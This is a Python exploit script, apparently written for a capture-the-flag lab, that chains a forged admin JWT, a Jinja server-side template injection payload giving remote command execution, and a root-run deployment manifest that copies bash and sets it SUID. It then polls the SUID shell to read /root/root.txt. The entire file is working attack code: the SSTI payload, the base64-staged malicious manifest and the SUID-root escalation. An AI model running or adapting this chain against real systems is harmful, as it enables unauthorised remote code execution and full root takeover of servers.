#!/usr/bin/env python3
"""Flag-2 chain v2: ink-deployer copy (root-owned) + chmod SUID within /opt/inkdrop
-> SUID-root bash -> read /root/root.txt. Driven over the admin SSTI RCE."""
import json, time, importlib.util
spec = importlib.util.spec_from_file_location("mfetch", "mfetch.py")
mf = importlib.util.module_from_spec(spec); spec.loader.exec_module(mf)
H = "app.journal.secdojo"; FORGED = open("forged_admin.jwt").read().strip()

def ssti(cmd):
    body = json.dumps({"template": "{{ cycler.__init__.__globals__.os.popen(c).read() }}", "context": {"c": cmd}})
    _, b = mf.http("POST", "/admin/template/preview", H,
                   {"Authorization": "Bearer " + FORGED, "Content-Type": "application/json"}, body)
    try: return json.loads(b).get("rendered", b.decode("latin1"))
    except Exception: return b.decode("latin1")

manifest = '''name: "pwn2"
version: "1.0.0"
actions:
  - type: copy
    src: /opt/inkdrop/deploy/bash
    dest: /opt/inkdrop/rootbash
  - type: chmod
    dest: /opt/inkdrop/rootbash
    mode: "4755"
'''
import base64
b_man = base64.b64encode(manifest.encode()).decode()

print("[*] stage bash copy in deploy/ (as inkdrop)")
print(ssti("cp /bin/bash /opt/inkdrop/deploy/bash && chmod +x /opt/inkdrop/deploy/bash && ls -la /opt/inkdrop/deploy/bash"))
print("[*] queue manifest")
print(ssti(f"echo {b_man} | base64 -d > /opt/inkdrop/deploy/queue/pwn2.yaml && cat /opt/inkdrop/deploy/queue/pwn2.yaml"))

flag = None
for i in range(13):
    time.sleep(10)
    out = ssti("/opt/inkdrop/rootbash -p -c 'id; cat /root/root.txt' 2>&1")
    print(f"  t+{(i+1)*10}s: {out.strip()[:140]}")
    if "flag_" in out:
        flag = out; break
    if i in (7, 11):
        print("   log:", ssti("tail -3 /var/log/ink-deployer.log 2>&1").strip())
        print("   rootbash:", ssti("ls -la /opt/inkdrop/rootbash 2>&1").strip())

print("\n===== RESULT =====")
if flag:
    print(flag.strip())
else:
    print("not yet:")
    print(ssti("ls -la /opt/inkdrop/rootbash 2>&1; echo ==LOG; tail -5 /var/log/ink-deployer.log 2>&1"))
